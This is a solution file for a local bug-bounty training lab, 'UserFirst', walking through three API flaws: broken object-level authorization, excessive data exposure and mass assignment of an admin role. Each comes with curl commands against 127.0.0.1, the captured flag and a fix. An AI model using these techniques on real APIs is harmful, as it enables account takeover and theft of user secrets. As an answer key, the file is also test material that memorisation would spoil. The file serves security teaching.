# UserFirst — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution userfirst`.

Start with `bountylab start userfirst` and open `http://127.0.0.1:18091`.
Sign in as `alice@test.local / Alice#2026`.

```powershell
'{"email":"alice@test.local","password":"Alice#2026"}' | Set-Content -Encoding ascii u.json
$token = (curl.exe -s -X POST http://127.0.0.1:18091/api/login -H "Content-Type: application/json" --data-binary "@u.json" | ConvertFrom-Json).token
```

---

## 1. `bola-user-objects` (high, CWE-639, 350 points)

**Root cause:** `GET /api/users/:id` returns any user without checking
that the id is yours.

```powershell
curl.exe -s http://127.0.0.1:18091/api/users/2 -H "Authorization: Bearer $token"
```

Bob's `internal_note` contains:

```
FLAG{b0l4_0n_us3r_0bj3cts_l34ks_4p1_k3ys}
```

**Fix:** answer only for `req.user.id`, or require an admin role.

---

## 2. `excessive-data-exposure` (high, CWE-213, 350 points)

**Root cause:** `GET /api/users` serializes the whole user objects
(passwords, API keys, internal notes) instead of a public view.

```powershell
curl.exe -s http://127.0.0.1:18091/api/users -H "Authorization: Bearer $token"
```

The admin record's `internal_note` contains:

```
FLAG{3xc3ss1v3_d4t4_3xp0sur3_l34ks_s3cr3ts}
```

**Fix:** return explicit DTOs (`{ id, email, role }`), never raw records.

---

## 3. `mass-assignment-role` (critical, CWE-915, 500 points)

**Root cause:** `PUT /api/users/me` does `Object.assign(user, req.body)`,
so any field can be set.

```powershell
'{"role":"admin"}' | Set-Content -Encoding ascii r.json
curl.exe -s -X PUT http://127.0.0.1:18091/api/users/me -H "Authorization: Bearer $token" -H "Content-Type: application/json" --data-binary "@r.json"
curl.exe -s http://127.0.0.1:18091/api/admin/flag -H "Authorization: Bearer $token"
```

```
FLAG{m4ss_4ss1gnm3nt_s3ts_th3_r0l3}
```

**Fix:** allow-list the updatable fields (`display_name`, `avatar`…), never
merge the raw body.

---

## Flags

Submit each with `bountylab submit userfirst <flag>`.
